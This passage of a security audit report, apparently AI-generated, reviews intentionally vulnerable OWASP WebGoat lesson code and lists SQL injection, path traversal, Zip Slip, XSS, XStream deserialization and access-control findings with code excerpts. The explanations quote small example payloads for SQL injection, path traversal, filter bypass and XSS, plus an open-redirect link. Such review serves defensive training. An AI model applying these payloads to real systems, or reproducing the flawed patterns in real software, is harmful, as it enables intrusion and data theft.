- **Explanation**: `validUsers` is an undelimited string (`"TomJerrySylvester"`), so `contains()` treats it as a substring test. A token claiming `user=Tom` (or `user=jerry`, `user=Sylvester`, etc.) passes validation, granting the attacker a recognized (non-guest) identity and access to user-view voting data without being one of the intended users. Attackers can also use this to satisfy the admin/user checks inconsistently across endpoints.

### [MEDIUM] Cookie set without security attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The session/access-token cookie is set without `HttpOnly`, `Secure`, or `SameSite` attributes. The bearer token is thus readable from JavaScript and can be transmitted/stored over plain HTTP, increasing the impact of any token theft or injection.

### [MEDIUM] Token issued with future `iat` and no `exp` validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token carries a deliberately future-dated `iat` and no expiration, and the parser is not configured to enforce any claims beyond signature. Tokens never expire, so a stolen or forged token remains valid indefinitely, and the “issued 10 days in the future” semantics undermine any time-based trust assumptions in downstream checks.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [SEVERITY] SQL injection via unsanitized `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
...
"SELECT key FROM jwt_keys WHERE id = '" + kid + "'"
```
- **Explanation**: The `kid` value taken directly from the JWT header is concatenated into the SQL statement, allowing an attacker to inject arbitrary SQL (e.g., `' OR '1'='1`) during signature verification. An attacker can enumerate/extract keys and circumvent signature verification, ultimately forging valid JWTs (e.g., as the privileged user) to pass verification and reach the account-deletion/success flow.

Note: this is intentionally insecure WebGoat training material, but it is a genuine, exploitable injection flaw in the shown code.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Secret logged in plaintext-equivalent (Base64) at application startup
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The per-instance credential is written to the application log on every initialization. Base64 is encoding, not encryption, so anyone with read access to the log (log aggregator, monitoring, a less-privileged operator) can trivially decode it and recover the Admin password, then authenticate via `/LogSpoofing/log-bleeding`. This renders the secret unprotected and entirely defeats the intended purpose of the random password.

Note: the endpoint comparing supplied credentials to this logged secret is the intentionally vulnerable behavior of this training lesson; I have not flagged the deliberate lesson logic itself.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Insufficient neutralization of user-controlled username for logged/rendered output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The username is only weakly filtered and is copied into the assignment output after only newline → `<br/>` conversion; tags such as `<script>`, event handlers, or other markup are not rejected. If the `output(...)` value is later logged or rendered without contextual escaping, attacker-controlled markup can spoof log entries or inject active content. Note: this is WebGoat's intentionally vulnerable training lesson, not a hardened production endpoint.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt via plain SHA-256
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort) / CWE-337 (Predictable Nonce/Salt)
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Passwords are converted to a hash with a single SHA-256 round using a static, predictable, short salt and no key-stretching (no PBKDF2/bcrypt/scrypt). An attacker who obtains the hash (or the predictable salt and username) can rapidly brute-force or precompute collisions, recovering candidate passwords and defeating authentication/confidentiality.

No other exploitable issue is evident in this file beyond the intentional demo design (e.g., requiring the plaintext password to compute the display hash, which is by design for the lesson).

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded secrets (password salts) in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: Salts/secrets are committed as public, static constants in source. Anyone with access to the source (or the shipped artifact) can read these values and reuse them for password-hash verification/precomputation, eliminating the per-user/per-purpose randomness a salt is meant to provide. (Note: the values are explicitly labeled "DeliberatelyInsecure" and appear to be intentional for the WebGoat training lesson; if this code ships outside the training environment this is a real hardcoded-secret weakness.)

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user-listing endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
}
```
```
@GetMapping(path = {"access-control/users"}, consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both `access-control/users` endpoints return the full user list (including per-user password-hash data via `DisplayUser`) with no authentication or authorization check. Any unauthenticated/unauthorized user can enumerate all users and retrieve the password-salted hashes, enabling further attacks against the account store. The `usersFixed` endpoint in the same file shows the intended pattern (checking `currentUser.isAdmin()` and returning 403), which is missing here.

### [HIGH] Unauthenticated user creation with privilege escalation via mass assignment
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-639 / CWE-284 (Improper Authorization / Access Control)
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) { ... }
}
```
- **Explanation**: The POST handler accepts a `User` object directly from the request body and persists it without any authorization check or field filtering. An attacker can submit a JSON body with `"admin": true` (or equivalent elevated flags) and create an administrator account, escalating privileges. The endpoint is also reachable on the `users-admin-fix` path without the admin guard that the GET on that path enforces.

Note: This file is part of WebGoat, a deliberately vulnerable training application — these flaws are intentional teaching material rather than production defects. They are reported as code weaknesses as requested.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Unvalidated redirect to attacker-controlled URL (Open Redirect)
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `redirect:` view with no validation, so an attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://attacker-controlled.example` and force a 302 to an external site. An attacker can use this to phish legitimate users (e.g., redirecting WebGoat sessions/credentials to a look-alike site), bypass same-site/referrer-based controls, and amplify social-engineering attacks. Because the redirect is effectively unauthenticated and unrestricted, no prior action is required beyond clicking the crafted link.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal via unsanitized user-supplied `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken directly from the request and concatenated into the upload directory with no normalization or allowlist checks. A value like `../../../../etc/cron.d/x` or an absolute path causes the file write to land outside the intended `PathTraversal/<username>` directory. An attacker can overwrite or create arbitrary files writable by the application (e.g., config, cron/startup files, or other users' profile directories). Note that `attemptWasMade`/`solvedIt` only *detect* when the write escapes the sandbox for lesson scoring — they do not prevent it, so the traversal itself reaches the filesystem unimpeded.

### [HIGH] Path traversal / unrestricted recursive delete via unvalidated `username`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is interpolated directly into a filesystem path and then the resulting directory is recursively deleted before being recreated. If `username` is attacker-influenceable or contains `..` segments (or is otherwise not constrained to a single, safe path component), this deletes and recreates arbitrary directories under the webapp filesystem (e.g., `/PathTraversal/../../<sensitive>`), causing destructive file removal and potentially rewriting state outside the intended area. The deletion happens before any validation of the target path.

### [MEDIUM] File read of unfiltered non-image file in profile-picture retrieval
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-552
- **Evidence**:
```
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream correctly filters to image extensions and selects a candidate, but the `map` lambda then opens `profileDirectoryFiles[0]` — the first file in the directory, regardless of whether it was the filtered image. A non-image file present in the directory (e.g., one uploaded with a traversal name or an unexpected extension) is therefore read and returned to the caller base64-encoded. If the directory is or can be made to contain sensitive files, arbitrary file contents can be exfiltrated to the caller who is authorized to fetch the profile picture.

Note: this is an intentionally vulnerable training application (OWASP WebGoat); the traversal paths above are the designed attack surfaces of the lesson rather than accidental defects. They are still reported here because they are real, exploitable behaviors in the shown code.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insufficient path sanitization via substring replace
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The "fix" only strips literal `../` substrings. An attacker can bypass it with overlapping/nested patterns such as `....//` (replace yields `../`), `..\\` / backslash variants on Windows, URL-encoded or double-encoded sequences, or mixed separators, allowing the profile image filename to resolve outside the intended upload directory. Because the resulting path is used to write/serve the uploaded profile file, this permits arbitrary file overwrite/read-adjacent behaviors within the server context and violates the traversal protection the lesson is meant to provide. Proper normalization (e.g., canonicalizing the path and verifying it stays under the allowed directory) is required instead of string replacement.

_Note: This is WebGoat, an intentionally vulnerable training application; the finding reflects the fact that the "fix" variant still contains a bypassable sanitization rather than a safe one._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via percent-encoded slash bypassing the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter only inspects the raw query string for literal `..` and `/`. Percent-encoded sequences (e.g. `id=..%2F..%2Fpath-traversal-secret`) pass the check because the raw query string contains `%2F`, not `/` and `..`. `request.getParameter("id")` then percent-decodes the value, so `new File(...)` resolves a path outside the `cats` directory, e.g. `../path-traversal-secret.jpg`. The second check `catPicture.getName()` only looks at the final path segment, so any file named `path-traversal-secret.jpg` anywhere on disk is returned verbatim via `FileCopyUtils.copyToByteArray(catPicture)`. An attacker can read arbitrary `*.jpg` (or matching-name) files outside the intended directory, and the `*.jpg` suffix and `getName()` check can be adjusted/bypassed by using filenames that match the secret pattern in other directories.

### [MEDIUM] Directory listing disclosure in the not-found branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: If the requested file does not exist (e.g. a deliberately nonexistent `id`), the endpoint enumerates and returns the names of every file in the parent directory (`PathTraversal/`) to the client. This leaks the application's internal file layout and reveals the presence of the sensitive `path-traversal-secret.jpg` file.

Note on context: this code lives in WebGoat, an intentionally vulnerable training application, so these defects are by design. They are reported here as concrete, exploitable weaknesses in the shown source; do not deploy this code as-is.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: unsanitized zip entry paths written to disk
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: Each zip entry name is used verbatim in `new File(tmpZipDirectory.toFile(), e.getName())` without normalizing or validating against the extraction directory. A malicious zip entry such as `../../some/path/file` (or an absolute path, depending on `File` behavior) resolves outside the intended temporary directory, allowing an authenticated user to overwrite or create arbitrary files writable by the application (e.g., profile/config files the application later reads). `StandardCopyOption.REPLACE_EXISTING` additionally lets the attacker overwrite existing files. Note also that `file.getOriginalFilename()` (line 72) is used unsanitized to resolve the uploaded zip — a crafted filename containing path separators can write the zip itself outside `tmpZipDirectory`. In real (non-training) deployments this would be a serious arbitrary-file-write vulnerability. Caveat: this file is part of WebGoat, a deliberately vulnerable training application — the Zip Slip behavior is the intentional lesson, not an accidental defect. It is not a safe pattern to copy into production code; a hardened version must canonicalize entries and ensure the destination stays within the extraction directory.

_No other issues found beyond the intentional lesson behavior._

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgeable unauthenticated session cookie enables impersonation
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-347
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  } catch (Exception e) {
    ...
  }
  if (users.containsKey(cookieUsername)) {
```
- **Explanation**: The login decision is based solely on decoding a client-supplied cookie (`EncDec.decode`) with no signature, MAC, or server-side session validation. Anyone can construct a cookie that decodes to "tom" (the hardcoded attack username, line 35) and obtain the success state / authenticated output for that user. The success path returns `success(this)` for `ATTACK_USERNAME` without verifying anything beyond a decodable cookie.

### [MEDIUM] Hardcoded credential map shipped in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Credentials are embedded in source and, combined with the forgeable cookie above (and the lowercased equality check in `credentialsLoginFlow`), are known to any party with access to the code, defeating the intended authentication.

### [MEDIUM] User-controlled values reflected into HTML response without escaping
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:80`
- **CWE**: CWE-79
- **Evidence**:
```java
private static final String COOKIE_INFO =
    "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s";
...
return informationMessage(this)
    .feedback("spoofcookie.login")
    .output(String.format(COOKIE_INFO, lowerCasedUsername, newCookie.getValue()))
    .build();
```
- **Explanation**: Both `lowerCasedUsername` (from the attacker-supplied `username` request parameter, line 65) and `cookieValue` (reflected verbatim in `cookieLoginFlow` at line 101 via `String.format(COOKIE_INFO, cookieUsername, cookieValue)`) are embedded into an HTML string output. Payloads containing markup/script are reflected into the response body, enabling XSS against users viewing the result (the format/`%s` path and the `<br />` markup suggest an HTML rendering pipeline that does not escape attacker input).

### [LOW] Session cookie set without HttpOnly/SameSite protections
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie is created without `HttpOnly` or `SameSite` attributes (only `Secure`). A client-side script — or a scripted page with access to the response — can read the value, and the missing SameSite attribute leaves the cookie exposed to cross-site requests, weakening the only control protecting the session.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie value protected by reversible encoding instead of authentication/encryption
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-916 (Improper Encryption of Data)
- **Evidence**:
```
  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: `encode`/`decode` provide no confidentiality or integrity—only Base64/Hex (reversible encodings) with a non-cryptographic string reversal. An attacker can trivially decode any cookie value (`Base64.decode` → `Hex.decode` → reverse) and, since the salt is only a suffix stripped after reversal, re-encode arbitrary values. This enables cookie value tampering/session spoofing, e.g. flipping a `role` or `isAdmin` cookie. Note this matches WebGoat's intentional PoC design (comment on line 14), so it is a deliberately insecure teaching artifact, not production hardening guidance.

### [LOW] `decode` can throw `StringIndexOutOfBoundsException` / malformed input handling
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-248 ( unchecked exceptions / poor bounds validation )
- **Evidence**:
```
  return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: If the decoded payload is shorter than the 10-character salt, `substring` throws `StringIndexOutOfBoundsException` (and `base64Decode`/`hexDecode` can throw on malformed input). This is an unhandled-exception/availability concern rather than exploitable privilege escalation on its own.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL injection via string-concatenated query built from user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed via `statement.executeQuery(query)` (line 72). An attacker can supply a crafted value (e.g., a UNION-based or stacked-statement payload, as the class comment itself documents) to read arbitrary data, bypass the `unionQueryChecker` regex (line 65, which is only used to pick the success message, not to sanitize), and influence the query results returned in the `AttackResult`. Note this is an intentionally vulnerable WebGoat training lesson rather than a production code path; if this code were ever deployed outside the training context, it is exploitable as a standard unauthenticated SQL injection.

### [MEDIUM] Bypassable input "check" used for control flow, not validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:65`
- **CWE**: CWE-20
- **Evidence**:
```java
return accountName.matches("(?i)(^[^-/*;)]*)(\\s*)UNION(.*$)");
```
- **Explanation**: The regex is the only thing distinguishing UNION usage, and it is used only to cosmetic branching. It is trivially bypassed (comments, whitespace, case variants, alternate UNION syntax), so it provides no actual protection. Notably it does not affect execution security (the query is executed regardless), so the real exposure is the concatenated query noted above; this merely confirms the input is not validated.

_Note: This file is part of WebGoat, an intentionally vulnerable training application; the SQL injection is by design for the lesson. The findings above describe the concrete weakness in the code itself, not a recommendation to exploit it._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL injection via string concatenation in user-controlled query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `action_string` is bound directly from the `POST /SqlInjection/attack10` request and concatenated into SQL without parameterization or escaping. An attacker can supply SQL fragments such as `' OR '1'='1` or payload-driven DB commands to alter the query, enumerate data, or otherwise manipulate the `access_log` table. The subsequent SQLException/table-existence logic does not prevent this; it only changes the response/feedback path after execution.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unsanitized string concatenation of `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` (`@RequestParam String userid`) is appended directly into the SQL string, while only `login_count` is bound via the PreparedStatement parameter. An attacker controls the `userid` request parameter and can inject arbitrary SQL (e.g. by closing the identifier and appending additional clauses), allowing them to bypass the intended filter, read arbitrary rows/tables, and escalate into further data extraction or manipulation depending on the database backend. The parameterized `?` for `login_count` does not protect the concatenated segment. (Note: this file is part of WebGoat, which is intentionally vulnerable for training; the flaw is still present as written.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL injection via concatenated query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` are attacker-controlled request parameters concatenated directly into SQL and executed via JDBC. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1` ) to bypass authentication checks, read other employees' rows/columns, and bypass the single-record success logic. Impact: full confidentiality loss of the employees table and data manipulation depending on the database account.

### [MEDIUM] Reflected XSS via unescaped HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Cell values (and column names at line 110) and the exception messages at lines 89/95 are inserted into the HTML response without encoding. Values returned by the query can contain attacker-influenced markup (e.g., crafted names/fields or query-error text), causing arbitrary script execution in the victim's browser when the attack result is rendered.

### [LOW] Log-injection hardening incomplete
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:132`
- **CWE**: CWE-89
- **Evidence**:
```
action = action.replace('\'', '"');
...
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `access_log` insert builds SQL by concatenation; the only mitigation is replacing single quotes with double quotes, which is inconsistent across databases and does not parameterize the statement. While the quote-swap largely blunts classic string-termination injection, the value remains unvalidated and unescaped for other contexts, so the log write is still a non-parameterized query and should use prepared statements.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

Note on context: this file is part of WebGoat (`org.owasp.webgoat.lessons.sqlinjection.introduction`), an intentionally vulnerable training application. The issues below are the designed lessons of the module, i.e., they exist deliberately so trainees can learn and practice SQL injection. That said, the code as written does contain real, exploitable patterns, and I'm flagging them as requested.

### [HIGH] SQL Injection via string concatenation into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: Both `name` and `auth_tan` come directly from request parameters (`@RequestParam`) and are concatenated into the SQL statement executed via `statement.execute(queryInjection)` and passed to `SqlInjectionLesson8.log(...)`. An attacker can break out of the string literal and inject arbitrary SQL, which is the intent of the lesson (e.g., manipulating `auth_tan`, updating salaries, bypassing the `auth_tan` filter). This is exploitable by design in this training app; it must never be used in production code.

### [MEDIUM] Reflected HTML injection via unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: `e.getMessage()` from the database driver is concatenated directly into HTML output. Because the failing query embeds user-controlled `name`/`auth_tan`, driver error messages can echo that input back, and if a query is crafted to contain markup, it can be reflected as unescaped HTML/script in the response (reflected XSS), consistent with the lesson's attack flow.

Bottom line: this is deliberately vulnerable training code, not a production service; do not deploy it. If you are reviewing this as an external production file and not the WebGoat training app, both findings are real and would need fixes (parameterized queries/prepared statements and output encoding / `StringEscapeUtils` or framework escaping, plus not reflecting raw exception text).

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [SEVERITY] HIGH Insecure XML deserialization via XStream (CWE-502)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The controller feeds attacker-controlled `payload` directly into `XStream.fromXML()` with no allowlist/blacklist of deserializable classes. XStream can instantiate arbitrary classes reachable through the loaded classloader, allowing deserialization of attacker-chosen objects (e.g., via known gadget chains such as those referenced by the in-code link to CVE-2013-7285 and later XStream/XML-serialization gadget issues). This can lead to arbitrary code execution or object-graph manipulation in the application context. The additional `.replace(...)` calls in `payload` only strip whitespace/angle-bracket spacing and do not filter class names or gadget elements, and `ignoreUnknownElements()` only ignores unknown XML tags — it does not prevent instantiation of known/aliased classes. Note: this appears to be an intentionally vulnerable learning lesson in the WebGoat training application; it must not be shipped as a loadable endpoint in a production deployment.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: `field1` is reflected into the response body without any encoding or sanitization, and the output is rendered as HTML. An attacker can supply `field1` containing a `<script>` payload (e.g. `<script>alert(1)</script>`) in the `/CrossSiteScripting/attack5a` request and have it execute in the victim's browser. The `XSS_PATTERN` check only guards `field2` (line 52) and does not filter `field1`, so the reflected content reaches the user unescaped. This is the intended lesson vulnerability (WebGoat is a deliberate training target), but as reviewed code it is a genuine reflected-XSS weakness with client-side script execution impact in the browser context of the WebGoat application.

Note: This is an intentionally vulnerable WebGoat lesson designed for security training; the reflection is the purpose of the lesson.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path traversal via user-controlled username in file path construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
...
Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The username is concatenated directly into a relative path with no validation of path separators or `..` sequences. If a username containing `../` (or absolute-ish path components) reaches this code, `new File(...)` resolves the path outside the intended `/XXE/<username>` directory, and `Files.writeString` will write `secret.txt` to an unintended location (e.g. overwrite/create files elsewhere in `webgoat.user.directory`). A low-integrity consequence is unintended overwrite of files the process can write.

### [LOW] Unlock/success bypass via empty stored file contents
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71-76`
- **CWE**: CWE-807
- **Evidence**:
```
var fileContentsForUser = userToFileContents.getOrDefault(user, "");
// Solution is posted by the user as a separate comment
if (commentStr.contains(fileContentsForUser)) {
    return success(this).build();
}
```
